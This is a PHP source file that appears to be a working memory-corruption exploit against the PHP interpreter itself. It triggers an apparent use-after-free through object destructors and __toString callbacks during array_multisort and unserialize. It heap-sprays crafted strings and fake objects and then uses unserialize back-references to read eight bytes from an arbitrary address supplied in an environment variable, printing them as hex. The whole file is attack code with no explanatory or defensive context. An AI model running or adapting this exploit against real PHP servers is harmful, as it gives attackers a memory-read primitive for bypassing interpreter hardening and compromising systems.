<?php
error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;
    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $leaked = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55 || self::$leaked) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $target = $GLOBALS['target'];
            $str_ptr = $target - 16;
            $addr_bytes = pack("P", $str_ptr);

            $base = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) {
                $base[40 + $j] = $addr_bytes[$j];
            }
            $base[48] = "\x06";
            $base[49] = "\x00";

            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
        }

        if (self::$leaked) return;

        foreach ([259, 261, 264, 266, 269, 271, 274, 276,
                  279, 281, 284, 286, 289, 291, 294, 296] as $r) {
            $result = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result) || !isset($result[0])) continue;
            $val = $result[0];
            if (!is_string($val)) continue;

            $raw_len = strlen($val);
            $val_bytes = substr($val, 0, 8);
            if (strlen($val_bytes) < 8) continue;

            $len_bytes = pack("P", $raw_len);
            echo bin2hex($len_bytes . $val_bytes);
            self::$leaked = true;
            $GLOBALS['_ca'][] = $result;
            return;
        }
    }
}

class Fake {
    public $pad;
    public static bool $read_triggered = false;

    function __toString() {
        if (!self::$read_triggered) {
            self::$read_triggered = true;

            $n = 128;
            $payload = "a:" . ($n * 2) . ":{";
            for ($i = 0; $i < $n; $i++) {
                $payload .= "i:$i;O:1:\"X\":0:{}";
                $payload .= "i:$i;i:0;";
            }
            $payload .= "}";
            @unserialize($payload);
        }
        return "x";
    }
}

class Evil {
    public $arr_ref;
    public static bool $freed = false;
    public static array $spray_fakes = [];

    function __toString() {
        if (!self::$freed && $this->arr_ref !== null) {
            self::$freed = true;
            $GLOBALS['_keepalive'] = $this;

            self::$spray_fakes = array_fill(0, 4000, null);

            for ($k = 9; $k >= 0; $k--) {
                $GLOBALS['a'][$k] = null;
            }

            for ($i = 0; $i < 4000; $i++) {
                $f = new Fake();
                $f->pad = $GLOBALS['target'];
                self::$spray_fakes[$i] = $f;
            }
        }
        return "x";
    }
}

$a = [];
for ($i = 0; $i < 10; $i++) {
    $o = new Evil();
    $o->arr_ref = true;
    $a[] = $o;
}
unset($o);
$GLOBALS['a'] = &$a;

array_multisort($a, SORT_STRING);
exit(0);
